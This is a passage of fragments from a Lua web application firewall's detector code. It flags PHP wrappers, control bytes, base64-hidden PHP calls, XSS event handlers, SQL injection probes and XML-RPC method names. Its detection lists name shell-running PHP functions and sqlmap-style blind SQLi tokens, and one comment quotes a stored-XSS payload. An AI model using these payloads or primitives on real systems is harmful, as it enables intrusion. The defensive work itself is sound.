-- Fragments of configs/lua/cfm_waf_detectors.lua at abf00942 (the detectors of these rules), in its
-- order: not a module, never loaded. Sites' names in the comments are left out.

-- ===== in the list of the file's upvalues: strip_sql_comments (301, 309, 319) and scan_str (301) (line 29)
      normalize, strip_sql_comments, scan_str,

-- ===== in _M.init(): the same two (line 53)
  strip_sql_comments                 = u.strip_sql_comments
  scan_str                           = u.scan_str

-- ===== 329 and 333: the pairs of a form (line 117)
-- The same pairs as { key, value }, both decoded.
local function _form_pairs(s, out)
  each_form_pair(s, nil, function(k, v)
    out[#out + 1] = { k, _form_unescape(v) }
  end)
  return out
end

-- ===== 305 (line 1047)
-- ─────────────────────────────────────────────────────────────────────────────
-- LOGONLY-CLASS SAFER ROLLOUT DETECTORS (existing)
-- ─────────────────────────────────────────────────────────────────────────────

function _M.detect_php_wrappers(args, body, _ns)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end

  if has(s, "php://")    then return "WRAP_PHP" end
  if has(s, "phar://")   then return "WRAP_PHAR" end
  if has(s, "data://")   then return "WRAP_DATA" end
  if has(s, "zip://")    then return "WRAP_ZIP" end
  if has(s, "expect://") then return "WRAP_EXPECT" end
  if has(s, "glob://")   then return "WRAP_GLOB" end

  return nil
end

-- ===== 601 (line 1065)
-- Detect suspicious ASCII control characters.
-- Excludes TAB/LF/CR by only matching:
--   0x01-0x08, 0x0B, 0x0C, 0x0E-0x1F
--
-- Safer rollout:
--   * always inspect args
--   * inspect body only for textual payloads
--   * skip multipart/form-data bodies (binary uploads are noisy by design)
-- Known legitimate endpoints whose body/args routinely carry binary or packed
-- bytes that are not UTF-8 text and are not an encoding-bypass attempt. The
-- ctrl-chars detector (601) skips these to avoid logonly FP
-- noise — observed heavily fleet-wide on Greek e-commerce admins + mobile
-- visitors (2026-06-25 five-server log review):
--   * WP Optimization Detective web-vitals store (packed metric payloads)
--   * WP media upload async-upload.php (raw image/file bytes)
local function is_known_binaryish_uri(uri)
  local u = lower(uri or "")
  if u == "" then return false end

  if u:match("^/wp%-json/optimization%-detective/")
     and has(u, "/url-metrics:store") then
    return true
  end

  local path = u:match("^[^?]*") or u
  if path:match("/wp%-admin/async%-upload%.php$") then
    return true
  end

  return false
end

-- The WordPress Optimization Detective beacon (the Performance Lab plugin's
-- url-metrics:store REST route): every visitor's browser posts it, and on
-- a site it carried control bytes for Greek visitors on every page
-- (2026-11-11..17). Exactly that route: the pretty permalink (with at most
-- one language segment in front, /en/wp-json/…), or ?rest_route= naming it on
-- the front controller. Anchored, or any request could skip 601 by carrying
-- the string (`/x.php/wp-json/…` reaches x.php as PATH_INFO, and a
-- rest_route= on /wp-login.php routes nothing).
local function is_od_url_metrics(uri, args)
  local OD_ROUTE = "/optimization-detective/v1/url-metrics:store"
  local u = lower(uri or "")
  local pre = u:match("^(.-)/wp%-json" .. OD_ROUTE:gsub("%-", "%%-") .. "/?$")
  if pre and (pre == "" or pre:match("^/[%w_%-]+$")) then return true end
  -- ?rest_route= only on the front controller (a WordPress language prefix
  -- such as /en/ or /pt-br/ allowed): on another app's /login it routes nothing.
  local lang = u:match("^/(%a%a)/") or u:match("^/(%a%a%-%a%a)/")
  local rest = lang and u:sub(#lang + 2) or u
  if not (rest == "/" or rest == "/index.php" or (lang and rest == "")) then
    return false
  end
  local rr = ("&" .. (args or "")):match("&rest_route=([^&]*)")
  if not rr then return false end
  rr = lower(_form_unescape(rr))
  return rr == OD_ROUTE or rr == OD_ROUTE:sub(2) or rr == OD_ROUTE .. "/"
end

-- Defined below detect_ctrl_chars (forward-declared: 601 calls it).
local is_textual_body_content_type

function _M.detect_ctrl_chars(args, body, headers, uri)
  if is_known_binaryish_uri(uri) then
    return false
  end
  if is_od_url_metrics(uri, args) then
    return false
  end

  -- The control bytes 601 flags: 0x01-0x1F except TAB, LF and CR (text).
  -- The query is searched as it arrives: a percent-encoded control byte
  -- (%01) is not decoded here.
  local a = args or ""
  if a ~= "" and a:find("[\x01-\x08\x0b\x0c\x0e-\x1f]") then
    return true
  end

  if not body or body == "" then
    return false
  end

  if not is_textual_body_content_type(php_content_type(headers)) then
    return false
  end

  -- In the body, 0x1E (the record separator) is not a hit: it is framing.
  -- Engine.IO v4 long-polling joins a POST's packets with it (Socket.IO,
  -- under any mount path), ASP.NET SignalR's JSON protocol ends every
  -- message with it, and RFC 7464 json-seq starts each record with it
  -- (2026-11-18, docs/waf.md FP case 13). None of them puts it in the query.
  if body:find("[\x01-\x08\x0b\x0c\x0e-\x1d\x1f]") then
    return true
  end

  return false
end

-- ===== above php_opener_leads(): declared here, so the definition below (`function is_textual_body_content_type`) is a local. With this line back, that one loses its `local` (line 1124)
local is_textual_body_content_type

-- ===== 304 (line 1477)
function _M.detect_b64_injection(body)
  if not body or body == "" then return nil end
  -- A base64 candidate must be at least 24 chars long; the body must be at least
  -- 25 bytes (the '=' plus 24 chars).  Skip the gmatch loop entirely for short bodies
  -- and bodies that contain no '=' assignment-style separator.
  if #body < 25 then return nil end
  if not body:find("=", 1, true) then return nil end

  -- B64_OBJ_INJECT (PHP object injection) is a LOW-PRIORITY FALLBACK: unlike every
  -- other marker here it fires at a capped `logonly` tier (cfm_waf.lua §33 burn-in),
  -- so it must never SHADOW a higher-tier hostile sibling. This detector returns on
  -- the first match, so returning the object tag eagerly would let an attacker
  -- prepend a serialized-object marker — in this candidate OR an earlier one — to
  -- downgrade a base64'd eval/system/union-select from challenge/block to logonly.
  -- Instead we REMEMBER an object hit and keep scanning; any hostile marker in this
  -- or a later candidate returns immediately and wins. The deferred object tag is
  -- returned only if no hostile marker is found anywhere. Audit F13.
  local deferred_obj = nil

  for candidate in body:gmatch("=([A-Za-z0-9+/]+=*)") do
    if #candidate >= 24 then
      local decoded = ngx.decode_base64(candidate)
      if decoded and #decoded >= 12 then
        local d = string.lower(decoded)

        if has(d, "$_get") or has(d, "$_post") or has(d, "$_cookie")
          or has(d, "$_server") or has(d, "$_session")
          or has(d, "$globals") or has(d, "http_raw_post_data") then
          return "B64_SUPERGLOBAL"
        end

        if has(d, "eval(")               then return "B64_EVAL" end
        if has(d, "assert(")             then return "B64_ASSERT" end
        if has(d, "exec(")               then return "B64_EXEC" end
        if has(d, "system(")             then return "B64_SYSTEM" end
        if has(d, "passthru(")           then return "B64_PASSTHRU" end
        if has(d, "shell_exec(")         then return "B64_SHELL_EXEC" end
        if has(d, "base64_decode(")      then return "B64_B64_DECODE" end
        if has(d, "gzinflate(")          then return "B64_GZINFLATE" end
        if has(d, "move_uploaded_file(") then return "B64_MOVEUPLOAD" end
        if has(d, "fsockopen(")          then return "B64_FSOCKOPEN" end
        if has(d, "curl_exec(")          then return "B64_CURL_EXEC" end
        if has(d, "file_get_contents(")  then return "B64_FILEGET" end

        if has(d, "<?php") or has(d, "<?=") then return "B64_PHP_TAG" end
        if has(d, "<script") then return "B64_XSS_SCRIPT" end
        if has(d, "<iframe") then return "B64_XSS_IFRAME" end
        if has(d, "<object") then return "B64_XSS_OBJECT" end

        if has(d, "union select")       then return "B64_SQLI_UNION" end
        if has(d, "insert into")        then return "B64_SQLI_INSERT" end
        if has(d, "information_schema") then return "B64_SQLI_SCHEMA" end

        -- Lowest priority (deferred — see the fallback note above the loop). PHP
        -- object-injection markers: a serialized object header O:<len>:"Class" or a
        -- custom-serialized C:<len>:"Class" (the unserialize() POP-chain gadget
        -- entry). `d` is lower()ed above, so match o:/c:. The %f[%a] frontier
        -- requires the marker to START a token — a real serialized object sits at
        -- string-start or after a structural delimiter (`;`, `{`) — so a word ending
        -- in o/c like foo:12:"bar" can't false-match. Objects only (not a:<len>:{
        -- arrays): only object unserialize triggers POP chains. (The old %bo%: used
        -- Lua's %b balanced-match by mistake — it asked for a literal '%' delimiter
        -- serialized data never contains, so this sub-rule matched nothing and was
        -- dead. Audit F13.)
        if not deferred_obj and (d:match('%f[%a]o:%d+:"') or d:match('%f[%a]c:%d+:"')) then
          deferred_obj = "B64_OBJ_INJECT"
        end
      end
    end
  end

  return deferred_obj
end

-- ===== 330 (line 1555)
-- Inline event-handler attribute names that carry reflected XSS (rule 302's, whose Lua is
-- gone, are in configs/cfm-waf.rules: a new one goes there too). Kept as an
-- explicit set (not a generic `on%a+=` match) so benign query params that just
-- happen to start with "on" — onboarding, online, once, onsale, ontime — never
-- match. Curated toward the AUTO-FIRING handlers (fire with no user
-- interaction: load/error/focus+autofocus, CSS animation/transition, SVG SMIL
-- begin/end, <details ontoggle>, popover onbeforetoggle, media autoplay) plus
-- the classic interaction handlers, since those are what reflected-XSS payloads
-- actually use.
local XSS_EVENT_HANDLERS = {
  -- auto-firing (no interaction required)
  onload = true, onerror = true, onfocus = true,
  onanimationstart = true, onanimationend = true, onanimationiteration = true,
  ontransitionstart = true, ontransitionrun = true, ontransitionend = true,
  ontransitioncancel = true,
  ontoggle = true, onbeforetoggle = true,
  onbegin = true, onend = true, onrepeat = true,          -- SVG SMIL animate/set
  onstart = true, onbounce = true, onfinish = true,       -- <marquee> auto-fire
  onpointerrawupdate = true, onpointerenter = true, onpointerover = true,
  onpointerdown = true, onpointerup = true, onpointermove = true,
  onpointerleave = true,
  onscroll = true, onscrollend = true,
  onplay = true, onplaying = true, oncanplay = true, oncanplaythrough = true,
  onended = true, onloadstart = true, onloadeddata = true, onloadedmetadata = true,
  ondurationchange = true, onpageshow = true,
  -- interaction handlers (classic reflected-XSS vectors)
  onmouseover = true, onmouseenter = true, onmouseleave = true,
  onmousemove = true, onmousedown = true, onmouseup = true, onmouseout = true,
  onclick = true, ondblclick = true, onauxclick = true, oncontextmenu = true,
  onwheel = true, onkeydown = true, onkeyup = true, onkeypress = true,
  oninput = true, onchange = true, onblur = true, onsubmit = true,
}

-- XSS in a POST body (rule 330, challenge_v2 since 2026-12-27). Rule 302 reads the path and the
-- query only, so a stored-XSS payload posted in a form field passed unseen:
-- LHC's chat-start email field took `x" onmouseover="alert(document.domain)"
-- data-x="` on 2026-10-22 and ran in the operator's browser. Explicit markup
-- only, on the decoded body (s: get_norm_body, lowercase). cfm.waf.log never
-- carries the body, so the tag is the only description of a hit:
--   TAG_HANDLER    a tag carrying an event handler (`<img src=x onerror=`,
--                  `<svg/onload=`, `<a href="x" onclick=`): `<` + a letter,
--                  then within the tag (no `<` / `>`) a blank, `+`, `/` or
--                  quote before the handler. Checked first, so markup with a
--                  quoted attribute before its handler is not called a
--                  breakout;
--   ATTR_BREAKOUT  no tag: a quote, then the handler (`x" onmouseover=`), or a
--                  blank right after the quote, a few attributes and the
--                  handler (`x" autofocus onfocus=`), never across a line or
--                  another quote. The blank keeps out prose: a JSON value
--                  ("set onclick=x"), an apostrophe (it's … onchange =), a
--                  multipart part header's closing quote;
--   SCRIPT_TAG     `<script` followed by a blank, `+`, `>` or `/`;
-- No `javascript:` tag: in its first 48 h on seven nodes (2026-10-22..24) it
-- was 2 826 of 2 831 hits and caught no attack — TranslatePress (trp-ajax.php)
-- and PixelYourSite post the page's own `href="javascript:void(0)"` links.
-- The LHC-style breakout (`x" onmouseover=`) is ATTR_BREAKOUT's.
-- The handler set is 302's plus handlers that fire without a click
-- (XSS_BODY_EXTRA_HANDLERS). The three loops run only
-- when the body holds an `on<word>=` at all.
-- Returns the tag or nil.
local XSS_BODY_EXTRA_HANDLERS = {
  onfocusin = true, onresize = true, onbeforeunload = true, onunload = true,
  onpagehide = true, onhashchange = true, onmessage = true, onpopstate = true,
  onanimationcancel = true, oncontentvisibilityautostatechange = true,
  onpointercancel = true, onselect = true, onpaste = true, ontouchstart = true,
  oninvalid = true,
}
local function xss_body_handler(h)
  return XSS_EVENT_HANDLERS[h] or XSS_BODY_EXTRA_HANDLERS[h]
end

function _M.detect_xss_body(s)
  if not s or s == "" then return nil end
  -- Does an `on<word>=` stand in it? Each word is read once.
  local named = false
  for word in s:gmatch("%f[%a](%a+)[%s+]*=") do
    if word:find("on%a") then named = true; break end
  end
  if named then
    -- Linear: a start is `<` + a letter, or a quote, and every run stops at
    -- the next angle bracket (or quote / line).
    for handler in s:gmatch("<%a[^<>]-[%s+/\"'](on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "TAG_HANDLER" end
    end
    for handler in s:gmatch("[\"'`][%s+/]*(on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "ATTR_BREAKOUT" end
    end
    for handler in s:gmatch("[\"'`][%s+/][^\"'`<>=\r\n]-[%s+/](on%a+)[%s+]*=") do
      if xss_body_handler(handler) then return "ATTR_BREAKOUT" end
    end
  end
  if s:find("<script[%s>/+]") then return "SCRIPT_TAG" end
  return nil
end

-- ===== 301, 309, 319 and 318 (line 1686)
-- sqlmap-class blind-SQLi primitives, split into two confidence tiers.
--
-- SQLI_BLIND_TOKENS: DBMS-unique time-based primitives that do NOT collide
-- with any ordinary word or method name, so they are safe at `challenge`
-- (rule 301, WAF_SQLI). "waitfor delay" never matches the English "wait
-- for" (no space in the token); pg_sleep / dbms_* / now()=sysdate() /
-- rlike / the select(sleep( structural forms are SQL-only.
local SQLI_BLIND_TOKENS = {
  -- MSSQL (time-based)
  "waitfor delay", "waitfor time",
  -- PostgreSQL (time-based)
  "pg_sleep",
  -- Oracle (time-based / heavy query)
  "dbms_pipe.receive_message", "dbms_lock.sleep",
  -- MySQL (time-based, SQL-anchored)
  "now()=sysdate()", "rlike sleep(", "select sleep(", "select(sleep(",
  -- MySQL error-based (exp + bitwise NOT; rare in normal code)
  "exp(~",
}

-- SQLI_LEXICAL_TOKENS: real SQLi primitives that ALSO collide
-- case-insensitively with legitimate code/content, so they ride a SEPARATE
-- rule (309, WAF_SQLI_LEXICAL) kept at `logonly` — observed, never
-- challenged — until the WAF FP review (docs/waf.md) clears them:
--   benchmark(      — the word "benchmark(" in perf/dev content
--   extractvalue(   — camelCase extractValue( in XML parsers / JS / Java
--   updatexml(      — camelCase updateXml( / updateXML(
--   floor(rand(     — valid PHP floor(rand(...))
--   randomblob(     — JS randomBlob(
--   or sleep( / and sleep( / ,sleep( / (sleep(  — shell/code prose and
--                     minified/nested calls ("x or sleep(3)")
local SQLI_LEXICAL_TOKENS = {
  "benchmark(", "extractvalue(", "updatexml(", "floor(rand(", "randomblob(",
  "or sleep(", "and sleep(", ",sleep(", "(sleep(",
}

-- sqli_scan_strings(s) returns (sc, scw): the comment-stripped scan string and
-- a copy with runs of '+'/whitespace collapsed to a single space (so a
-- form-urlencoded space arriving as '+' or '%20' still matches the spaced
-- tokens). The three SQLi detectors below take this (sc, scw) pair directly so
-- the engine can compute it ONCE per scan surface (get_sqli_ua/get_sqli_ab,
-- memoized) instead of each rule recomputing strip_sql_comments + the collapse
-- on the same string — audit F30b. Exported for the engine's memoized getters.
-- `query` = true for the path+query surface: its strip also reads each
-- parameter alone and keeps `/*!…*/` content (util.strip_sql_comments_query);
-- the args+body surface keeps the plain strip (see there why).
local function sqli_scan_strings(s, query)
  local sc = (query and util and util.strip_sql_comments_query or strip_sql_comments)(s or "")
  return sc, (sc:gsub("[+%s]+", " "))
end
_M.sqli_scan_strings = sqli_scan_strings

function _M.detect_sqli(sc, scw)
  -- sc = comment-stripped scan string (catches UN/**/ION SE/**/LECT bypass);
  -- scw = its '+'/whitespace-collapsed copy. Both are precomputed by the engine
  -- (double URL-decode already applied upstream by normalize()/scan_str()).

  -- Space-bearing tautology tokens are matched against `scw` (runs of
  -- '+'/whitespace collapsed to one space), NOT `sc`. A form/query space
  -- arrives as '+', and PHP (parse_str/$_GET/$_POST) et al. decode '+'
  -- ->space before the SQL runs, so the backend sees `union select` while
  -- `sc` (which preserves '+') still reads `union+select`. Checking these
  -- against `sc` let `1+union+select+…`, `1+or+1=1`, `'+or+'1'='1` evade
  -- rule 301 (block) even though the `%20`/space forms were caught — a
  -- first-try bypass. `scw` also folds double separators
  -- (`union%20%20select`, `union++select`) that a single-space substring
  -- test on `sc` misses. The `%`-encoded fallbacks stay on `sc` for the
  -- rare partial-decode case; `information_schema` has no separator so the
  -- two strings are equivalent for it.
  -- UNION SELECT: matched on scw (so `union+select` / `union%20%20select`
  -- collapse to `union select`) BUT gated on a value-terminator right before
  -- `union` — a digit, quote, or close-paren — or string start. Real UNION
  -- injection breaks out of an existing value first, and the common form
  -- `?id=1+union+select+…` lands the terminator as the trailing DIGIT of the
  -- value (`1 union`), not the `=`. Legit English keeps "union" as a NOUN
  -- after a word (`credit union select account`, `trade union selection`,
  -- `reunion selected`), which must NOT hit this BLOCK rule — a bare
  -- `has(scw,"union select")` would 403 them, because the '+'→space collapse
  -- turns the signature into a plain two-word substring (the '+' form the
  -- block-tier FP burn-in never saw, since pre-fix '+' wasn't collapsed).
  --
  -- Deliberately EXCLUDED from the terminator class, all to avoid real FPs
  -- where the collapse would otherwise create `<sep> union select<word>`:
  --   `=` — `?q=union+select+board` ("Union Select Board" municipal search,
  --         `?q=union+selectmen`) begins the value with the noun "union";
  --         the bare-value `?id=union+select` injection (no leading digit) is
  --         the rare form and is given up here rather than block those.
  --   `/` `,` — legit paths (`/union+selected+news`) and CSV values
  --         (`a,union+select,b`); negligible UNION-injection signal.
  -- Known residual GAPS (pre-existing, NOT closed here — they need the
  -- keyword/separator-tolerant rewrite tracked in docs/roadmaps, with its own
  -- FP burn-in per CLAUDE.md §6): `union all select`, `union distinct select`,
  -- `union(select`, and `union/**/select` (strip_sql_comments collapses the
  -- last to `unionselect`). This fix closes only the '+'-encoding bypass of
  -- the existing adjacent-`union select` signature.
  -- A SQL literal/keyword operand also breaks out of an unquoted value with
  -- NO digit/quote/paren before `union`: `?id=null union select`,
  -- `?enabled=true union select`, `1 is null union select`. `null`/`true`/
  -- `false` are complete valid operands, so the UNION executes; they end in a
  -- letter, so the char-class gate above misses them — match them explicitly.
  -- (The pre-fix plain-substring check caught these; dropping them would
  -- REGRESS vs the shipped rule. `true union select` / `null union select` as
  -- legit prose is SQL-speak, not natural language — negligible FP.)
  if scw:find("[%d'\"%)] ?union select")
     or scw:find("null ?union select")
     or scw:find("true ?union select")
     or scw:find("false ?union select")
     or scw:sub(1, 12) == "union select" then
    return true
  end
  if has(sc,  "union%20select")     then return true end
  if has(sc,  "information_schema") then return true end
  -- `' or '1'='1` needs quotes and ` or 1=1` keeps its leading space (so
  -- "operator 1=1" / "for 1=1" don't hit) — both stay FP-safe on scw, where
  -- the '+' form (`1+or+1=1`) now collapses to the space form we match.
  if has(scw, " or 1=1")            then return true end
  if has(sc,  " or%201=1")          then return true end
  if has(scw, "' or '1'='1")       then return true end
  if has(sc,  "%27%20or%20%271%27%3d%271") then return true end

  -- DBMS-unique time-based blind family (sqlmap).
  for i = 1, #SQLI_BLIND_TOKENS do
    if has(scw, SQLI_BLIND_TOKENS[i]) then return true end
  end

  -- sqlmap boolean-blind arithmetic inference tail, e.g.
  -- "-1 OR 2+481-481-1=0+0+0+1". The "=0+0+0+1" constant is stable across
  -- the randomised operands; keep '+' literal so it matches `sc`.
  if has(sc, "=0+0+0+1") then return true end

  return false
end

-- detect_sqli_probe: probe shapes seen passing on the fleet, rule 301, for the
-- PATH + QUERY surface only (2026-11-18, 8 nodes x 8 days of access logs:
-- attack traffic only, no legitimate request matched; docs/waf.md "SQLi
-- gaps, 2026-11-18"). Not run on the body: these were measured on queries,
-- and a body carries SQL consoles (Adminer) and code snippets.
--   ' order by 3--     the column-count probe that precedes a UNION; the
--                      closing comment (`--` reads ` --` after the query
--                      strip, or `#`) is what makes it SQL, not a sort
--                      parameter.
--   procedure analyse( MySQL's error-based probe, usually wrapped in
--                      /*!NNNNN…*/ (the query strip keeps that content); the
--                      fleet read measured the wrapped form, so the bare
--                      token is gated on a value break like the others.
--   and 'x'='x         the same-word tautology, either quote, after a value
--                      break: `') and ('x'='x`, `" and "a"="a`.
--   1 and 1=1          the boolean probe, after a value break (digit,
--                      quote, paren), ending its parameter or followed by
--                      SQL punctuation (a quote, paren, `;`, a comment):
--                      `1 and 1=1 is a basic operation` is prose (a
--                      BlazeHTTP white sample).
--   utl_inaddr.get_host_address(  Oracle's out-of-band / error-based probe.
function _M.detect_sqli_probe(sc, scw)
  -- each pattern runs only once a plain find has seen its keyword: most
  -- queries hold none of them, and the plain finds cost a fraction of the
  -- patterns (the result is the same)
  if has(scw, "order by") then
    if scw:find("[%d'\"%)] ?order by %d+ ?%-%-")
       or scw:find("[%d'\"%)] ?order by %d+ ?#") then
      return true
    end
  end
  if has(scw, "procedure analyse") and scw:find("[%d'\"%)] ?procedure analyse ?%(") then
    return true
  end
  if has(scw, "and 1=1") then
    if scw:find("[%d'\"%)] and 1=1 ?[&#'\";%)%-]")
       or scw:find("[%d'\"%)] and 1=1 ?$") then
      return true
    end
  end
  if has(scw, "=") and scw:find("['\"]") then
    if (has(scw, "and") and scw:find("[%d'\"%)] ?and ?%(? ?(['\"])([%w_]+)%1 ?= ?%1%2%f[^%w_]"))
       or (has(scw, "or") and scw:find("[%d'\"%)] ?or ?%(? ?(['\"])([%w_]+)%1 ?= ?%1%2%f[^%w_]")) then
      return true
    end
  end
  if has(scw, "utl_inaddr.get_host_address(") then return true end
  return false
end

-- detect_sqli_blind_lexical matches the word/method-colliding blind tokens
-- (SQLI_LEXICAL_TOKENS). Wired to rule 309 at `logonly` so it cannot break
-- a legitimate app (XML parser / updater / custom script) during the trial.
function _M.detect_sqli_blind_lexical(sc, scw)
  for i = 1, #SQLI_LEXICAL_TOKENS do
    if has(scw, SQLI_LEXICAL_TOKENS[i]) then return true end
  end
  return false
end

-- union_mid_hit: is there `union<mid>select` in a VALUE-BREAK context on scw?
-- `mid` is a Lua-pattern fragment for what sits between union and select — the
-- SAME value-terminator guard as detect_sqli's `union select` (a digit / quote /
-- close-paren, or a null/true/false operand, right before `union`) so a legit
-- noun phrase ("credit union all selected") is not matched. No string-start
-- branch here: like rule 301's final form, a bare value-leading `union` (only a
-- `=` before it) is deliberately given up to avoid FPs, and the scan string is
-- uri.."?"..args so `union` never sits at position 1 in practice.
local function union_mid_hit(scw, mid)
  local body = "union" .. mid .. "select"
  return scw:find("[%d'\"%)] ?" .. body) ~= nil
      or scw:find("null ?" .. body) ~= nil
      or scw:find("true ?" .. body) ~= nil
      or scw:find("false ?" .. body) ~= nil
end

-- detect_sqli_union_variant matches UNION-based injection whose UNION and SELECT
-- are separated by an obfuscation that the adjacent-`union select` signature
-- (detect_sqli, rule 301) misses:
--   * a keyword — `union all select` / `union distinct select`;
--   * a parenthesis — `union(select`;
--   * an inline comment — `union/**/select`, which strip_sql_comments collapses
--     to `unionselect` (the comment removes the very space the 301 signature
--     needs); the same collapse applied to the keyword form yields
--     `unionallselect` / `uniondistinctselect` (`union/**/all/**/select`).
-- `UNION ALL SELECT` in particular is at least as common as plain UNION SELECT.
-- Gated on the same value-terminator guard as rule 301 (see union_mid_hit), and
-- ridden on a SEPARATE rule at `logonly` for a real-traffic burn-in before any
-- promotion to challenge/block (CLAUDE.md §6; docs/waf.md). Returns true/false.
function _M.detect_sqli_union_variant(sc, scw)
  -- Literal prefilter: every union_mid_hit target is `union<mid>select`, so the
  -- literal `union` is a NECESSARY substring of scw for any hit. Bail before the
  -- six (×4-alternation = 24) unanchored pattern scans when it is absent — the
  -- overwhelming clean-traffic case. Behaviour-identical (all paths still need
  -- `union`); this is the single most expensive SQLi detector on clean GETs.
  if not has(scw, "union") then return false end
  if union_mid_hit(scw, " all ")      then return true end
  if union_mid_hit(scw, " distinct ") then return true end
  if union_mid_hit(scw, "%(")         then return true end -- union(select
  if union_mid_hit(scw, "")           then return true end -- unionselect (union/**/select collapsed)
  if union_mid_hit(scw, "all")        then return true end -- unionallselect (union/**/all/**/select)
  if union_mid_hit(scw, "distinct")   then return true end -- uniondistinctselect (comment-collapsed)
  return false
end

-- Superglobal / variable-override probe. A request parameter whose KEY is a
-- PHP superglobal / reserved name (e.g. `?_SERVER[x]=`, `&GLOBALS[x]=`, or
-- `_GET[x]=` in the body) is a PHP variable-poisoning attempt against code
-- using extract() / import_request_variables() / register_globals-style
-- patterns — the value gets injected as the named PHP variable.
--
-- Anchored to a parameter boundary so it matches the param NAME, not the
-- value: each pattern requires a `?`/`&`/`;` delimiter immediately before the
-- name and a `=` or `[` immediately after. Ordinary fields whose name merely
-- ENDS in one of these (`db_server=`, `mail_server=`, `name_server=`) are
-- preceded by a non-delimiter byte and do NOT match; a superglobal appearing
-- as a value (`?x=_server`) is preceded by `=` and does NOT match either.
-- An edge proxy can only flag this (it can't unset the key the way an
-- in-process PHP WAF does), so this ships at `logonly` (rule 318).
local SUPERGLOBAL_PATTERNS = {}
do
  local names = {
    "_get", "_post", "_request", "_cookie", "_server",
    "_env", "_files", "_session", "globals",
  }
  for i = 1, #names do
    SUPERGLOBAL_PATTERNS[i] = { name = names[i], pat = "[?&;]" .. names[i] .. "[=%[]" }
  end
end

function _M.detect_superglobal_override(uri, args, _s)
  -- Prefix a delimiter so a name at the very start of the scan string is
  -- still preceded by a boundary; normalize() has already lowercased and
  -- url-decoded, so an uppercase `_SERVER` / encoded `%5B` is covered.
  local s = "&" .. (_s or scan_str(uri, args))
  for i = 1, #SUPERGLOBAL_PATTERNS do
    if string.find(s, SUPERGLOBAL_PATTERNS[i].pat) then
      return SUPERGLOBAL_PATTERNS[i].name
    end
  end
  return nil
end

-- ===== 510 and 511 (line 2306)
-- The method names an XML-RPC body calls, as WordPress's IXR_Message reads
-- them. IXR collects character data into one buffer that every start tag and
-- every end tag clears; comments and processing instructions do not touch it;
-- CDATA sections and character / predefined entity references add their
-- text; at </methodName> the method is trim(buffer) (the last one is the
-- call). This reader replays exactly those events over the body, in one
-- linear pass (plain finds only: a pattern with `.-` over attacker text was
-- seconds of CPU per 32 KB request), and returns every name. So
-- `system&#46;multicall`, `<![CDATA[system.multicall]]>`,
-- `system<!---->.multicall`, `junk<x/>system.multicall` (the text after the
-- last inner tag) and `<methodName a=">">` all read as IXR reads them, and
-- padding cannot push the name out of the 2 KB window the rule used to read.
-- Names are lowercased (IXR is case-sensitive; reading more is the safe side)
-- and at most XMLRPC_MAX_NAME bytes long. The edge reads the first
-- waf_body_max_len bytes of a body (32 KB): a name past them is unseen.
local XMLRPC_MAX_NAME = 256
-- The edge's body cap (cfm_cfg.lua waf_body_max_len, from the same env).
local XMLRPC_HIDDEN_LEN = tonumber(os.getenv("CFM_WAF_BODY_MAX_LEN") or "") or 32768
-- The calls that legitimately run past the edge's body cap (a media upload,
-- a long post). A cut body whose last visible name is anything else was
-- padded: IXR calls the LAST name, which may sit past the cut.
local XMLRPC_BIG_CALLS = {
  ["wp.uploadfile"] = true, ["metaweblog.newmediaobject"] = true,
  ["wp.newpost"] = true, ["wp.editpost"] = true, ["metaweblog.newpost"] = true,
  ["metaweblog.editpost"] = true, ["wp.newpage"] = true, ["wp.editpage"] = true,
  ["blogger.newpost"] = true, ["blogger.editpost"] = true, ["wp.newcomment"] = true,
  ["wp.editcomment"] = true,
}
local XML_ENT = { amp = "&", lt = "<", gt = ">", quot = '"', apos = "'" }
local function xml_text(t)
  if not t:find("&", 1, true) then return t end
  return (t:gsub("&(#?)([%w]+);", function(hash, v)
    local cp
    if hash == "" then return XML_ENT[v] end
    if v:sub(1, 1) == "x" then cp = tonumber(v:sub(2), 16) else cp = tonumber(v) end
    if cp and cp < 128 then return string.char(cp) end
    return "?"
  end))
end
local PHP_TRIM = { [32] = true, [9] = true, [10] = true, [13] = true, [0] = true, [11] = true }
local function php_trim(t)
  local i, j = 1, #t
  while i <= j and PHP_TRIM[t:byte(i)] do i = i + 1 end
  while j >= i and PHP_TRIM[t:byte(j)] do j = j - 1 end
  return t:sub(i, j)
end
local function xmlrpc_method_names(body)
  -- IXR_Message::parse first drops ONE `<?xml…?>` lying wholly in the first
  -- 100 bytes of the (trimmed) body, wherever it sits — inside a tag or an
  -- attribute value too (preg_replace('/<\?xml.*?\?>/s', …, 1), case-
  -- sensitive). Replay that before reading, or the span desyncs the reader.
  body = php_trim(body)
  local h = body:sub(1, 100)
  local xs = h:find("<?xml", 1, true)
  local xe = xs and h:find("?>", xs + 5, true)
  if xe then body = body:sub(1, xs - 1) .. body:sub(xe + 2) end
  -- One text buffer, reused (nb = its live length): a fresh table per tag
  -- was most of the cost on a body of tiny tags. Bytes compared, not subs.
  local lb, names, buf, nb = lower(body), {}, {}, 0
  local n, pos = #lb, 1
  local function close_name()
    -- Lowercased again: an entity decodes to its own case (`&#x46;` is F).
    names[#names + 1] = lower(php_trim(table.concat(buf, "", 1, nb))):sub(1, XMLRPC_MAX_NAME)
  end
  while pos <= n do
    local lt = lb:find("<", pos, true)
    local stop = (lt or n + 1) - 1
    if stop >= pos then
      nb = nb + 1; buf[nb] = xml_text(lb:sub(pos, stop))
    end
    if not lt then break end
    local c1, c2, c3 = lb:byte(lt + 1, lt + 3)
    if c1 == 33 and c2 == 45 and c3 == 45 then                -- <!-- … -->
      local e = lb:find("-->", lt + 4, true)
      if not e then break end
      pos = e + 3
    elseif c1 == 33 and c2 == 91 and lb:sub(lt, lt + 8) == "<![cdata[" then
      local e = lb:find("]]>", lt + 9, true)
      if not e then break end
      nb = nb + 1; buf[nb] = lb:sub(lt + 9, e - 1)
      pos = e + 3
    elseif c1 == 63 then                                      -- <? … ?>
      local e = lb:find("?>", lt + 2, true)
      if not e then break end
      pos = e + 2
    elseif c1 == 33 then                                      -- <!DOCTYPE …>
      local e = lb:find(">", lt + 2, true)
      if not e then break end
      pos = e + 1
    else
      -- A start or end tag: its end is the first `>` outside a quoted
      -- attribute value.
      local j, e = lt + 1, nil
      while true do
        local k = lb:find("[\"'>]", j)
        if not k then break end
        local c = lb:byte(k)
        if c == 62 then e = k; break end
        local q = lb:find(c == 34 and '"' or "'", k + 1, true)
        if not q then break end
